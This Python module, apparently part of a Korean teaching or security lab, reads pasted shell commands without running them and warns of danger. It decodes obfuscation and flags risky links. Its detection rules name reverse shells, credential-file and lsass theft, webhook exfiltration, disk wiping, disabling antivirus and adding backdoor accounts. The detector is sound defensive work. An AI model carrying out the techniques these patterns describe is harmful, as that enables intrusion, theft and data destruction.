"""수상한 명령 살펴보기: 붙여 넣은 PowerShell, cmd, bash 명령이 무엇을 하는지 실행하지 않고 읽는다.

숨겨 적은 부분(-EncodedCommand, base64, 쪼갠 글자)을 풀고, 풀린 명령도 같은 규칙으로 다시 본다.
명령이 받아 오는 파일은 받지 않으므로, 그 안에 무엇이 들었는지는 알 수 없다.
"""

import base64
import binascii
import ipaddress
import re
import zlib
from dataclasses import dataclass, field
from urllib.parse import urlsplit

from flask import render_template, request

from lab.code_base import cover
from lab.pcap_base import SEVERITY_ORDER, clean

MAX_TEXT, MAX_ROWS, MAX_LAYERS, MAX_PLAIN = 100_000, 1000, 12, 200_000

FETCH = re.compile(
    r"\b(?:curl|wget|aria2c|iwr|irm|invoke-webrequest|invoke-restmethod|downloadstring|downloadfile|downloaddata|openread|start-bitstransfer)\b"
    r"|\bbitsadmin\b.{0,80}/transfer|\bcertutil\b.{0,80}-(?:urlcache|verifyctl)", re.I)
# 받은 글을 파일로 남기지 않고 바로 실행하는 모양
RUN = re.compile(
    r"\b(?:iex|invoke-expression)\b|\|\s{0,5}(?:sudo\s{1,5}(?:-\S{1,20}\s{1,5}){0,4})?(?:/\S{0,40}/)?(?:ba|z|da|k|a)?sh(?=$|[\s\"';)&|`])|\|\s{0,5}(?:sudo\s{1,5})?(?:python3?|perl|ruby|node|php|pwsh|powershell)\b"
    r"|\b(?:ba|z|da)?sh\s{1,5}-\w{0,5}c\s{1,5}[\"']?(?:\$\(|`)|\b(?:ba|z|da)?sh\s{1,5}<\(|\b(?:source|eval)\s{1,5}[\"']?(?:<\(|\$\(|`)|\[scriptblock\]::create", re.I)
# 받은 파일을 실행하는 모양
OPEN_FILE = re.compile(r"\bstart-process\b|\b(?:saps|invoke-item)\b|\bchmod\s{1,5}(?:[ugoa]{0,4}\+\w{0,3}x|[0-7]?7[0-7]{2})|(?:^|[;&|])\s{0,5}(?:start\s|&\s{0,3}[\"'$(]|\.{0,2}[\\/][\w./\\-]{1,200}(?:\.exe|\.sh|\.bat|\.cmd)?\s{0,5}(?:$|[;&|]))", re.I)
DECODER = re.compile(r"frombase64string|\bbase64\s{1,5}(?:-\w{0,3}d|-D|--decode)|\bopenssl\s{1,5}(?:base64|enc)\b|\bb64decode\b|\batob\b|(?:powershell|pwsh)(?:\.exe)?\b", re.I)
ENCODED = re.compile(r"[A-Za-z0-9+/]{16,}={0,2}")
FLAG = re.compile(r"\s[-/\u2013](?:e|ec|en[a-z]{0,13})\s{1,5}[\"']?[A-Za-z0-9+/]{16}", re.I)
LINK = re.compile(r"\b(?:https?|ftp|hxxps?)://[^\s\"'`<>|;,(){}\[\]]{3,500}", re.I)
SHELL = re.compile(r"\b(?:powershell|pwsh|cmd)(?:\.exe)?\b", re.I)
INVISIBLE = re.compile("[\u200b-\u200f\u202a-\u202e\u2060-\u2069\ufeff\u00ad]")
PADDING = re.compile(r"\S[ \t]{60,}\S")
PROOF = re.compile(r"not a robot|captcha|cloudflare|verif(?:y|ication)|human|press\s{1,5}enter|로봇이? 아닙|사람인지|본인 확인|보안 확인|인증 ?번호", re.I)
COMMENT = re.compile(r"(?:(?<=\s)|^)(?:#|::|rem\s).{0,500}", re.I)
SEND = re.compile(
    r"\bcurl\b.{0,300}?\s(?:-d|-F|-T|--data(?:-\w{1,12})?|--form|--upload-file)[\s=@]|\b(?:iwr|irm|invoke-webrequest|invoke-restmethod)\b.{0,300}?-method\s{1,5}[\"']?(?:post|put)"
    r"|\bupload(?:string|file|data)\b|\bwget\b.{0,300}?--post-(?:data|file)|\bscp\s|\|\s{0,5}(?:nc|ncat)\s", re.I)
MESSENGER = re.compile(r"api\.telegram\.org/bot|discord(?:app)?\.com/api/webhooks", re.I)
STORE = re.compile(
    r"\blogin data\b|\blocal state\b|cookies\.sqlite|key4\.db|logins\.json|wallet\.dat|\.ssh/(?:id_\w{1,20}|[\w-]{0,30}key)(?!\w|\.pub)|\.aws/credentials|/etc/shadow|\b(?:procdump|comsvcs|minidump)\w{0,10}\b.{0,200}\blsass\b|\blsass\b.{0,60}\.dmp\b|mimikatz|\breg\s{1,5}save\s{1,5}hklm\\s(?:am|ystem|ecurity)"
    r"|find-(?:generic|internet)-password|\\exodus\\|metamask|\.git-credentials", re.I)
ENV_FILE = re.compile(r"(?<![\w.])\.env(?!\w|\.(?:example|sample))", re.I)  # 평소에도 읽는 파일이라, 밖으로 보낼 때만 알린다
# 열쇠를 쓰거나 만드는 평범한 명령. 열쇠를 읽어 가는 것이 아니다.
USE_KEY = re.compile(r"(?:\s-[if]\s{0,3}|\bssh-add\s{1,5}|\bchmod\s{1,5}\d{3,4}\s{1,5})[\"']?[^\s\"']{0,200}\.ssh/(?:id_\w{1,20}|[\w-]{0,30}key)", re.I)
# 많은 사람이 쓰는 설치 안내의 주소. 같은 주소라도 https일 때만 본다.
WELL_KNOWN = re.compile(
    r"https://(?:sh\.rustup\.rs|get\.docker\.com|get\.scoop\.sh|community\.chocolatey\.org/install\.ps1|astral\.sh/uv/|bun\.(?:sh|com)/install|deno\.land/|claude\.ai/install\.|get\.pnpm\.io/|install\.python-poetry\.org"
    r"|deb\.nodesource\.com/|get\.helm\.sh|raw\.githubusercontent\.com/(?:Homebrew/install|nvm-sh/nvm|ohmyzsh/ohmyzsh|helm/helm)/)", re.I)
SHORT = {"bit.ly", "tinyurl.com", "t.co", "is.gd", "cutt.ly", "rebrand.ly", "goo.gl", "t.ly", "rb.gy", "shorturl.at"}
PASTE = {"pastebin.com", "paste.ee", "hastebin.com", "transfer.sh", "rentry.co", "cdn.discordapp.com", "file.io", "gofile.io", "catbox.moe", "files.catbox.moe"}

HIDDEN_ARG = re.compile(
    r"""((?:--?(?:password|passwd|pass|token|secret|api-?key|access-?key)|\b[\w-]{0,40}(?:password|passwd|secret|token|api_?key|access_?key))(?:\s{0,3}[=:]\s{0,3}|\s{1,5}))("[^"]{1,300}"|'[^']{1,300}'|[^\s"';|&)]{1,300})""", re.I)
AUTH = re.compile(r"(\b(?:bearer|basic)\s{1,5})[\w.+/=~-]{6,2000}", re.I)
LOGIN = re.compile(r"((?:\s-u\s{0,3}|\s--user[ =])[\"']?[^\s:\"']{1,80}:)[^\s\"']{1,200}")
SHORT_PASSWORD = re.compile(r"(\b(?:mysql|mysqldump|mariadb|sshpass)\b.{0,200}?\s-p)[^\s\"']{1,200}", re.I)
SECURE = re.compile(r"(\bconvertto-securestring\s{1,5}(?:-string\s{1,5})?)(?:\"[^\"]{1,300}\"|'[^']{1,300}')", re.I)
NET_USER = re.compile(r"(\bnet1?(?:\.exe)?\s{1,5}user\s{1,5}[^\s/]{1,60}\s{1,5})[^\s/]{1,200}", re.I)
BOT = re.compile(r"(api\.telegram\.org/bot|/api/webhooks/)[^\s\"']{1,300}", re.I)
QUERY_SECRET = re.compile(r"([?&][\w-]{0,30}(?:token|key|sig|signature|secret|password|auth|code)=)[^&\s\"']{1,500}", re.I)


@dataclass(frozen=True)
class Rule:
    key: str
    severity: str
    title: str
    pattern: re.Pattern
    why: str
    good: str = ""


def rule(key, severity, title, pattern, why, good=""):
    return Rule(key, severity, title, re.compile(pattern, re.I), why, good)


RULES = [
    rule("shell", "높음", "이 컴퓨터를 남에게 넘겨줌",
         r"/dev/tcp/|\b(?:nc|ncat|netcat)(?:\.exe)?\s.{0,120}-\w{0,4}[ec]\s{1,5}\S{0,40}(?:sh|cmd|powershell)|\bbash\s{1,5}-i\s{0,5}[>&]|sockets\.tcpclient|\bsocat\b.{0,200}\bexec:|\bmkfifo\b.{0,300}\b(?:nc|ncat|telnet)\s",
         "안쪽에서 바깥으로 먼저 접속해 셸을 붙여 주는 모양(리버스 셸)입니다. 상대가 이 컴퓨터에서 명령을 마음대로 실행합니다. 방화벽은 들어오는 접속만 막는 경우가 많아 그대로 지나갑니다."),
    rule("lolbin", "높음", "윈도우에 든 프로그램을 빌려 실행함",
         r"\bmshta(?:\.exe)?[\"']?\s{1,20}[\"']?(?:https?:|vbscript:|javascript:|\\\\)|\bregsvr32\b.{0,200}(?:/i:\s{0,3}[\"']?http|scrobj)|\brundll32\b.{0,200}(?:javascript:|https?:|\\\\[\w.-]{1,100}[@\\])|\bcertutil\b.{0,80}-(?:urlcache|decode|verifyctl)"
         r"|\bbitsadmin\b.{0,80}/transfer|\bwmic\b.{0,200}\bprocess\s{1,5}call\s{1,5}create|\b[cw]script\b.{0,200}https?:|\bconhost\b.{0,60}--headless",
         "윈도우에 원래 들어 있는 프로그램이라 백신이 덜 의심하는 점을 노립니다. 인터넷의 스크립트를 실행하는 데에 평범한 사용자가 쓸 일은 거의 없습니다."),
    rule("msi", "중간", "인터넷의 설치 파일을 바로 설치함", r"\bmsiexec\b.{0,200}https?:", "받은 파일을 눈으로 확인할 틈 없이 설치합니다. 설치 파일은 관리자 권한으로 무엇이든 할 수 있습니다."),
    rule("defense", "높음", "백신이나 방화벽을 끔",
         r"\bset-mppreference\b.{0,200}-disable\w{1,60}|\badd-mppreference\b.{0,200}-exclusion|amsiutils|amsiinitfailed|\b(?:sc|net)(?:\.exe)?\s{1,5}(?:stop|delete|config)\s{1,5}\"?(?:windefend|wscsvc|mpssvc|sense)|\bset-netfirewallprofile\b.{0,200}-enabled\s{1,5}\"?(?:\$?false)"
         r"|\bnetsh\b.{0,60}\bfirewall\b.{0,60}\b(?:state\s{1,5}off|opmode.{0,20}disable)|\bsetenforce\s{1,5}0|\bufw\s{1,5}disable|\bsystemctl\s{1,5}(?:stop|disable|mask)\s.{0,60}\b(?:ufw|firewalld|apparmor|auditd|clamav)|\bspctl\s{1,5}--(?:master|global)-disable|\bcsrutil\s{1,5}disable|\benablelua\b.{0,60}\s0\b",
         "뒤이어 들어올 것을 막지 못하게 합니다. 정상 프로그램의 설치 안내에 이런 줄이 있으면 그 프로그램부터 의심하세요.",
         "# 끄지 말고, 막힌 까닭을 먼저 봅니다(PowerShell).\nGet-MpThreatDetection | Select-Object -First 5"),
    rule("quarantine", "중간", "맥의 실행 전 검사를 건너뜀", r"\bxattr\b.{0,60}(?:com\.apple\.quarantine|\s-\w{0,3}c\w{0,3}\s)", "맥은 받은 앱을 처음 열 때 만든 사람을 확인합니다. 이 명령은 그 표시를 지워 검사 없이 열리게 합니다."),
    rule("wipe", "높음", "파일이나 디스크를 지움",
         r"\brm\s{1,5}(?:-\S{1,40}\s{1,5}){1,5}[\"']?(?:/|~/?|\$home/?|/\*|~/\*|/(?:home|etc|usr|var|boot)/?\*?)[\"']?(?=$|[\s;&|])|--no-preserve-root|\bmkfs(?:\.\w{1,10})?\s|\bdd\b.{0,200}\bof=/dev/(?:sd|nvme|vd|hd|disk)|>\s{0,3}/dev/(?:sd|nvme|vd)\w"
         r"|:\s{0,3}\(\s{0,3}\)\s{0,3}\{.{0,40}:\s{0,3}\||\bformat(?:\.com)?\s{1,5}[a-z]:|\b(?:del|erase|rd|rmdir)\b(?:\s{1,5}/\w){1,5}\s{1,5}[\"']?(?:[a-z]:\\?(?:users|windows)?\\?\*?|%userprofile%)[\"']?(?=$|[\s;&|])"
         r"|\bremove-item\b.{0,120}(?:[a-z]:\\|\$env:userprofile|\$home|~)[\"'\\*]{0,3}(?=$|[\s;&|])",
         "되돌릴 수 없습니다. 휴지통으로 가지 않고 바로 지워지거나, 컴퓨터가 멈춥니다."),
    rule("backup", "높음", "되돌릴 길을 없앰", r"\bvssadmin\b.{0,60}\bdelete\b|\bwbadmin\b.{0,60}\bdelete\b|\bshadowcopy\b.{0,40}\bdelete\b|\bbcdedit\b.{0,100}(?:recoveryenabled\s{1,5}(?:no|off)|ignoreallfailures)|\bcipher\s{1,5}/w",
         "윈도우가 만들어 둔 복원용 사본을 지웁니다. 랜섬웨어가 파일을 잠그기 바로 전에 꼭 하는 일입니다."),
    rule("admin", "높음", "계정을 만들거나 관리자 권한을 줌",
         r"\bnet1?(?:\.exe)?\s{1,5}(?:user\s.{0,200}/add|localgroup\s.{0,200}/add)|\bnew-localuser\b|\badd-localgroupmember\b|\buseradd\b.{0,200}(?:-o\b|-u\s{0,3}0\b)|\bnopasswd\b.{0,40}all|>{1,2}\s{0,5}/etc/(?:passwd|sudoers)|\btee\b.{0,60}/etc/sudoers",
         "컴퓨터에 새 문을 만드는 일입니다. 직접 하려던 일이 아니라면, 원래 비밀번호를 바꿔도 그 계정으로 다시 들어옵니다."),
    rule("sshkey", "높음", "남의 SSH 열쇠를 등록함", r">{1,2}\s{0,5}\S{0,100}authorized_keys|\btee\b.{0,100}authorized_keys", "이 파일에 적힌 열쇠의 주인은 비밀번호 없이 들어옵니다. 내 열쇠가 맞는지 확인하세요.", "# 내 열쇠는 이렇게 등록합니다.\nssh-copy-id me@server"),
    rule("persist", "중간", "켤 때마다 저절로 실행되게 함",
         r"\bschtasks(?:\.exe)?\b.{0,20}/create|\bregister-scheduledtask\b|\\currentversion\\run(?:once)?\b|\\start menu\\programs\\startup|\bcrontab\s{1,5}-(?!\w)|>{1,2}\s{0,5}\S{0,20}/etc/cron|/library/launch(?:agents|daemons)|\bnew-service\b|\bsc(?:\.exe)?\s{1,5}create\b|>{1,2}\s{0,5}[\"']?(?:~|\$home|/home/\w{1,40})/\.(?:bashrc|zshrc|profile|bash_profile)",
         "컴퓨터를 껐다 켜도 다시 실행됩니다. 설치 프로그램도 쓰는 방법이라, 등록되는 것이 무엇인지 봐야 합니다."),
    rule("trace", "중간", "한 일의 기록을 지움", r"\bwevtutil(?:\.exe)?\s{1,5}cl\b|\bclear-eventlog\b|\bhistory\s{1,5}-\w{0,2}c|\bunset\s{1,5}histfile|\bhistfile=/dev/null|\brm\b.{0,60}\.(?:bash|zsh)_history|\bhistorysavepath\b|\bclear-history\b|/runmru\b|\\runmru\b",
         "나중에 무슨 일이 있었는지 알아내기 어렵게 합니다."),
    rule("tls", "중간", "인증서 확인을 끔", r"\bcurl\b.{0,300}?\s(?:-\w{0,6}k\w{0,6}|--insecure)(?=\s|$)|--no-check-certificate|-skipcertificatecheck|servercertificatevalidationcallback|--trusted-host\b|--(?:extra-)?index-url[\s=]{1,3}http:",
         "받는 길에 누가 내용을 바꿔치기해도 알 수 없습니다."),
    rule("window", "중간", "창을 숨기고 실행함", r"(?:powershell|pwsh)(?:\.exe)?\b.{0,300}?\s[-/]w[a-z]{0,10}\s{1,5}[\"']?(?:h|1\b)|-windowstyle\s{1,5}[\"']?h|\bcreatenowindow\b", "화면에 아무것도 보이지 않아, 실행된 줄도 모르게 합니다. 직접 쓰는 명령이라면 숨길 까닭이 없습니다."),
    rule("policy", "낮음", "스크립트 실행 제한을 풂", r"\bset-executionpolicy\b.{0,100}(?:bypass|unrestricted)|\s[-/]e(?:p|x[a-z]{0,14})\s{1,5}[\"']?(?:bypass|unrestricted)", "실수로 스크립트를 여는 것을 막는 장치입니다. 정식 설치 안내에도 나오는 줄이라, 이것만으로는 나쁜 명령인지 알 수 없습니다."),
    rule("open", "낮음", "누구나 고칠 수 있게 함", r"\bchmod\s{1,5}(?:-R\s{1,5})?0?777\b", "서버의 다른 프로그램도 이 파일을 바꿀 수 있습니다. 필요한 사람에게만 권한을 줍니다.", "chmod 644 파일   # 폴더와 실행 파일은 755"),
]
# (모양, 뜻). 명령을 배우는 사람을 위한 풀이
PARTS = [(re.compile(p, re.I), name, meaning) for p, name, meaning in [
    (r"\b(?:powershell|pwsh)(?:\.exe)?\b", "powershell", "윈도우의 명령 프로그램을 켭니다."),
    (r"\bcmd(?:\.exe)?\s{1,5}/[ck]", "cmd /c", "옛 명령 프롬프트로 뒤의 명령을 실행합니다."),
    (r"\s[-/]nop(?:rofile)?\b", "-NoProfile", "내 설정 파일을 읽지 않고 켭니다."),
    (r"\s[-/]noni\w{0,12}\b", "-NonInteractive", "묻지 않고 실행합니다."),
    (r"\s[-/]e(?:p|x[a-z]{0,14})\s{1,5}[\"']?bypass", "-ExecutionPolicy Bypass", "스크립트 실행 제한을 이번만 무시합니다."),
    (r"\s[-/]w[a-z]{0,10}\s{1,5}[\"']?(?:h|1\b)", "-WindowStyle Hidden", "창을 보이지 않게 합니다."),
    (r"\s[-/](?:e|ec|en[a-z]{0,13})\s{1,5}[\"']?[A-Za-z0-9+/]{16}", "-EncodedCommand", "뒤의 긴 글을 풀어 명령으로 실행합니다."),
    (r"\b(?:iwr|invoke-webrequest)\b", "iwr (Invoke-WebRequest)", "인터넷에서 내용을 받습니다."),
    (r"\b(?:irm|invoke-restmethod)\b", "irm (Invoke-RestMethod)", "인터넷에서 글을 받습니다."),
    (r"\bdownloadstring\b", "DownloadString", "인터넷에서 글을 받아 파일로 남기지 않고 메모리에 둡니다."),
    (r"\bdownloadfile\b", "DownloadFile", "인터넷에서 파일을 받아 저장합니다."),
    (r"\b(?:iex|invoke-expression)\b", "iex (Invoke-Expression)", "글을 명령으로 실행합니다."),
    (r"\bfrombase64string\b|\bbase64\s{1,5}(?:-\w{0,3}d|--decode)", "base64 풀기", "글자로 바꿔 적은 내용을 원래대로 되돌립니다."),
    (r"\bstart-process\b|\bsaps\b", "Start-Process", "프로그램을 실행합니다."),
    (r"-verb\s{1,5}[\"']?runas", "-Verb RunAs", "관리자 권한을 달라고 합니다."),
    (r"\$env:(?:temp|tmp|appdata|localappdata)|%(?:temp|tmp|appdata|localappdata)%", "임시 폴더", "눈에 잘 띄지 않는 폴더입니다."),
    (r"\bmshta\b", "mshta", "웹 페이지처럼 생긴 프로그램(HTA)을 실행합니다."),
    (r"\bcurl\b", "curl", "인터넷에서 내용을 받거나 보냅니다."),
    (r"\bwget\b", "wget", "인터넷에서 파일을 받습니다."),
    (r"\|\s{0,5}(?:sudo\s.{0,20})?(?:ba|z|da)?sh\b", "| sh", "앞에서 나온 글을 명령으로 실행합니다."),
    (r"\bsudo\b", "sudo", "관리자(root) 권한으로 실행합니다."),
    (r"\bchmod\b.{0,20}(?:\+x|7[0-7]{2})", "chmod +x", "파일을 실행할 수 있게 합니다."),
    (r"\bnohup\b|&\s{0,3}disown|\bsetsid\b", "nohup", "창을 닫아도 계속 돌게 합니다."),
    (r"(?:2>&1|>\s{0,3}/dev/null|2>\s{0,3}\$null|out-null)", "> /dev/null", "결과나 오류를 화면에 보이지 않게 합니다."),
]]
SAFE_RUN = {
    "unix": "# 먼저 받아서 읽어 보고 실행합니다.\ncurl -fsSLo install.sh '공식 안내의 주소'\nless install.sh\nsh install.sh",
    "windows": "# 먼저 받아서 읽어 보고 실행합니다.\nInvoke-WebRequest '공식 안내의 주소' -OutFile install.ps1\nnotepad install.ps1\n.\\install.ps1",
}


@dataclass
class Layer:
    name: str
    text: str
    raw: str  # 쪼갠 글자를 이어 붙이기 전
    source: list = field(default_factory=list)


@dataclass
class Issue:
    severity: str
    title: str
    source: str
    why: str
    good: str = ""
    where: str = ""


@dataclass
class Link:
    shown: str
    host: str
    notes: list


@dataclass
class Looked:
    issues: list
    layers: list
    links: list
    parts: list
    verdict: str
    danger: bool
    notes: list = field(default_factory=list)


def covered(text: str) -> str:
    """비밀 값을 가리고 긴 base64를 줄인다."""
    for pattern in (AUTH, HIDDEN_ARG, LOGIN, SHORT_PASSWORD, SECURE, NET_USER, BOT, QUERY_SECRET):
        text = pattern.sub(lambda m: m[1] + "****", text)
    text = cover(text)
    return re.sub(r"[A-Za-z0-9+/]{60,}={0,2}", lambda m: f"{m[0][:12]}…(글자 {len(m[0])}개)", text)


def plain(text: str) -> str:
    """일부러 쪼개거나 끼워 넣은 글자를 걷어 낸다. 실행하지 않으므로 흔한 방법만 푼다."""
    text = INVISIBLE.sub("", text).replace("${IFS}", " ").replace("$IFS", " ")
    text = re.sub(r"[ \t]{0,20}[\\`^]\r?\n[ \t]{0,20}", " ", text)
    text = re.sub(r"(?<=\w)[`^](?=\w)", "", text)
    text = re.sub(r"\[char\]\s{0,3}(\d{2,3})", lambda m: f"'{chr(int(m[1]))}'" if 32 <= int(m[1]) < 127 and m[1] not in ("39", "34") else m[0], text, flags=re.I)
    text = re.sub(r"""\(?\s?(["'])((?:\{\d\}){2,20})\1\s{0,3}-f\s{0,3}((?:'[^'\n]{0,60}'\s{0,3},?\s{0,3}){2,20})\)?""", formatted, text)
    text = re.sub(r"'\s{0,5}\+\s{0,5}'|\"\s{0,5}\+\s{0,5}\"", "", text)
    return re.sub(r"""(?<=[A-Za-z])(?:''|"")(?=[A-Za-z])|(?<=[A-Za-z])'([A-Za-z])'(?=[A-Za-z])|(?<=[A-Za-z])"([A-Za-z])"(?=[A-Za-z])""", lambda m: m[1] or m[2] or "", text)


def formatted(m):
    words = re.findall(r"'([^'\n]{0,60})'", m[3])
    picks = [int(n) for n in re.findall(r"\{(\d)\}", m[2])]
    return "'" + "".join(words[n] for n in picks) + "'" if max(picks) < len(words) else m[0]


def readable(text: str) -> bool:
    return len(text) >= 4 and sum(c.isprintable() or c in "\r\n\t" for c in text) >= len(text) * 0.95 and sum(c.isascii() for c in text) >= len(text) * 0.6


def unpack(data: bytes) -> bytes:
    if data[:2] == b"\x1f\x8b":
        try:
            return zlib.decompressobj(47).decompress(data, MAX_PLAIN)
        except zlib.error:
            pass
    return data


def decode(word: str):
    """base64로 적은 글을 푼다. (글, 종류). 풀리지 않으면 빈 글."""
    try:
        data = base64.b64decode(word + "=" * (-len(word) % 4), validate=True)
    except (binascii.Error, ValueError):
        return "", ""
    data = unpack(data)[:MAX_PLAIN]
    if data[:2] == b"MZ" or data[:4] == b"\x7fELF":
        return "", "program"
    for encoding in (["utf-16-le", "utf-8"] if data[1:80:2].count(0) * 3 > len(data[1:80:2]) else ["utf-8"]):
        try:
            text = data.decode(encoding)
        except UnicodeDecodeError:
            continue
        if readable(text):
            return text, "text"
    return "", ""


def peel(text: str):
    """숨겨 적은 층을 차례로 푼다. ([Layer], 프로그램이 들었는지)"""
    layers, seen, program = [], set(), False
    waiting = [("붙여 넣은 명령", text)]
    while waiting and len(layers) < MAX_LAYERS:
        name, raw = waiting.pop(0)
        layer = Layer(name, plain(raw), raw)
        layers.append(layer)
        if not DECODER.search(layer.text):
            continue
        for word in dict.fromkeys(ENCODED.findall(layer.text)):
            if word in seen or len(seen) > 200:
                continue
            seen.add(word)
            found, kind = decode(word)
            program = program or kind == "program"
            if found:
                waiting.append((f"풀어낸 내용 {len(layers) + len(waiting)}", found))
    return layers, program


def rows_of(text):
    return [row.strip() for row in text.splitlines() if row.strip()][:MAX_ROWS]


def shown(row, at=0):
    """찾은 곳이 보이게 한 줄을 자른다."""
    row = covered(row[:20_000])
    return clean(row, 400) if at < 300 else "…" + clean(row[max(0, min(at, len(row)) - 200):], 400)


def look_links(layers):
    links = {}
    for layer in layers:
        for m in LINK.finditer(layer.text):
            url = m[0].rstrip(".")
            try:
                host = (urlsplit(url).hostname or "").lower()
            except ValueError:
                host = ""
            notes = []
            try:
                address = ipaddress.ip_address(host)
            except ValueError:
                address = None
            mine = host == "localhost" or address is not None and address.is_loopback
            if not mine and url.lower().startswith(("http:", "hxxp:", "ftp:")):
                notes.append("암호화 없이 받아, 길에서 바꿔치기할 수 있음")
            if not mine and address is not None:
                notes.append("이름 없이 IP 주소로 적음")
            if mine:
                notes.append("이 컴퓨터 자신")
            if host in SHORT:
                notes.append("줄인 주소라 진짜 가는 곳이 보이지 않음")
            if host in PASTE:
                notes.append("누구나 올릴 수 있는 곳")
            if WELL_KNOWN.match(url):
                notes.append("널리 쓰는 설치 안내의 주소")
            links.setdefault(url, Link(clean(covered(url), 200), host, notes))
    return list(links.values())[:50]


def find_run(layer, links, veiled):
    """인터넷에서 받아 실행하는지. Issue나 None."""
    body = "\n".join(COMMENT.sub("", row) for row in rows_of(layer.text))
    fetch = FETCH.search(body)
    run = fetch and (RUN.search(body) or OPEN_FILE.search(body))
    if not run:
        return None
    direct = bool(RUN.search(body))
    urls = [m[0] for m in LINK.finditer(body)]
    known = bool(urls) and all(WELL_KNOWN.match(u) for u in urls)
    odd = [n for link in links for n in link.notes if n not in ("널리 쓰는 설치 안내의 주소", "이 컴퓨터 자신")]
    windows = bool(re.search(r"powershell|\b(?:iex|iwr|irm)\b|invoke-|downloadstring|\$env:|start-process", body, re.I))
    row = next((r for r in rows_of(layer.text) if FETCH.search(r)), "")
    severity = "높음" if veiled or odd else "낮음" if known else "중간"
    why = "받은 글을 파일로 남기지 않고 바로 실행해서, 무엇이 실행됐는지 나중에도 알 수 없습니다. " if direct else "받은 파일을 이어서 실행합니다. "
    if severity == "높음":
        why += "숨기거나 못 믿을 곳에서 받는 모양이 함께 있어 악성코드를 까는 명령과 같습니다."
    elif known:
        why += "주소는 널리 쓰는 설치 안내와 같습니다. 그 프로그램을 깔려던 것이 맞는지, 안내를 공식 사이트에서 봤는지 확인하세요."
    else:
        why += "정식 설치 안내에도 흔한 모양이라 이것만으로는 나쁜 명령인지 알 수 없습니다. 주소의 주인을 믿을 수 있는지가 전부입니다."
    found = FETCH.search(row)
    return Issue(severity, "인터넷에서 받아 바로 실행함" if direct else "인터넷에서 받은 파일을 실행함", shown(row, found.start() if found else 0), why,
                 "" if severity == "높음" else SAFE_RUN["windows" if windows else "unix"], layer.name)  # 악성 명령에 받아서 실행하는 법을 알려 주지 않는다


def look_command(text: str):
    text = text[:MAX_TEXT].replace("\0", "")
    if not text.strip():
        return None
    layers, program = peel(text)
    links, issues, seen = look_links(layers), [], set()
    split = [layer for layer in layers if len(FETCH.findall(layer.text) + RUN.findall(layer.text) + SHELL.findall(layer.text)) > len(FETCH.findall(layer.raw) + RUN.findall(layer.raw) + SHELL.findall(layer.raw))]
    hidden = bool(INVISIBLE.search(text.lstrip("\ufeff")))
    veiled = len(layers) > 1 or bool(split) or hidden or program
    for layer in layers:
        for r in RULES:
            if r.key in seen:
                continue
            for row in rows_of(layer.text):
                bare = COMMENT.sub("", row)
                if m := r.pattern.search(bare):
                    seen.add(r.key)
                    issues.append(Issue(r.severity, r.title, shown(row, m.start()), r.why, r.good, layer.name))
                    veiled = veiled or r.key == "window"
                    break
    joined = "\n".join(COMMENT.sub("", row) for layer in layers for row in rows_of(layer.text))
    for layer in layers:
        if "run" not in seen and (issue := find_run(layer, links, veiled)):
            seen.add("run")
            issues.append(issue)
    joined = USE_KEY.sub(" ", covered(joined))
    sent = SEND.search(joined)
    away = bool(sent or MESSENGER.search(joined))
    if m := STORE.search(joined) or away and not (sent and sent.group().startswith("scp")) and ENV_FILE.search(joined):
        issues.append(Issue("높음" if away else "중간", "비밀번호나 열쇠가 든 파일을 빼돌림" if away else "비밀번호나 열쇠가 든 파일을 건드림", shown(joined[max(0, m.start() - 80):m.end() + 200].replace("\n", " ")),
                            "브라우저에 저장한 비밀번호, 로그인 쿠키, SSH 열쇠, 지갑, 서버의 비밀 값이 든 곳입니다. " + ("같은 명령에 밖으로 보내는 부분도 있습니다." if away else "백업처럼 까닭이 있는 일인지 확인하세요.")))
    elif m := MESSENGER.search(joined):
        issues.append(Issue("중간", "메신저로 내용을 보냄", shown(joined[max(0, m.start() - 80):m.end() + 80].replace("\n", " ")), "알림에도 쓰지만, 훔친 것을 받는 곳으로도 흔히 씁니다. 받는 방이 내 것인지 확인하세요."))
    if program:
        issues.append(Issue("높음", "프로그램이 통째로 들어 있음", "", "긴 글을 풀면 실행 파일이 나옵니다. 파일을 받지 않은 것처럼 보이게 해 백신을 피하는 방법입니다."))
    if len(layers) > 1:
        issues.append(Issue("중간", "명령을 알아볼 수 없게 적음", shown(next((r for r in rows_of(text) if ENCODED.search(r)), "")), "읽는 사람과 백신이 알아채지 못하게 글자를 바꿔 적었습니다. 따옴표를 피하려고 쓰는 관리 프로그램도 있으니, 풀어낸 내용이 무엇인지가 중요합니다."))
    if split:
        row = next((r for r in rows_of(split[0].raw) if plain(r) != r), "")
        issues.append(Issue("높음", "글자를 일부러 쪼갬", shown(row), "명령 이름 사이에 `^`, 따옴표, `+` 같은 글자를 끼워 검사를 피했습니다. 사람이 쓰는 명령에는 없는 모양입니다."))
    if hidden:
        issues.append(Issue("높음", "눈에 보이지 않는 글자가 있음", shown(INVISIBLE.sub("□", next((r for r in rows_of(text) if INVISIBLE.search(r)), ""))), "화면에 보이는 것과 실제로 실행되는 것이 다를 수 있습니다. `□`로 표시한 자리에 있습니다."))
    padded = covered(text)
    if m := PADDING.search(padded):
        issues.append(Issue("중간", "뒤로 밀어 숨긴 부분이 있음", shown(re.sub(r"[ \t]{60,}", " …빈칸… ", padded[max(0, m.start() - 100):m.end() + 100])), "빈칸을 길게 넣으면 좁은 실행 창에는 끝부분만 보입니다. 앞에 있는 진짜 명령을 보지 못하게 하는 방법입니다."))
    proof = next((m[0] for layer in layers for row in rows_of(layer.text) for m in COMMENT.finditer(row) if PROOF.search(m[0])), "")
    if proof and issues:
        issues.append(Issue("높음", "사람인지 확인하는 척하는 말이 붙어 있음", shown(proof.strip()), "가짜 '로봇이 아닙니다' 화면이 시키는 대로 붙여 넣게 하는 속임수(ClickFix)입니다. 실행 창에는 뒤쪽의 이 말만 보입니다. 진짜 확인 화면은 명령을 붙여 넣으라고 하지 않습니다."))
    issues.sort(key=lambda i: SEVERITY_ORDER.index(i.severity))
    worst = issues[0].severity if issues else ""
    verdict = {"높음": "실행하지 마세요", "중간": "출처를 확인하기 전에는 실행하지 마세요", "낮음": "출처가 맞는지만 확인하세요"}.get(worst, "위험한 부분을 찾지 못했습니다")
    parts = [(name, meaning) for pattern, name, meaning in PARTS if any(pattern.search(layer.text) for layer in layers)]
    notes = []
    if FETCH.search(joined):
        notes.append("받아 오는 파일의 내용은 보지 않았습니다. 같은 주소가 사람에 따라 다른 파일을 주기도 합니다.")
    if len(layers) == 1 and FLAG.search(layers[0].text) or len(layers) >= MAX_LAYERS:
        notes.append("풀지 못한 부분이 남아 있습니다. 풀지 못한 명령은 실행하지 마세요.")
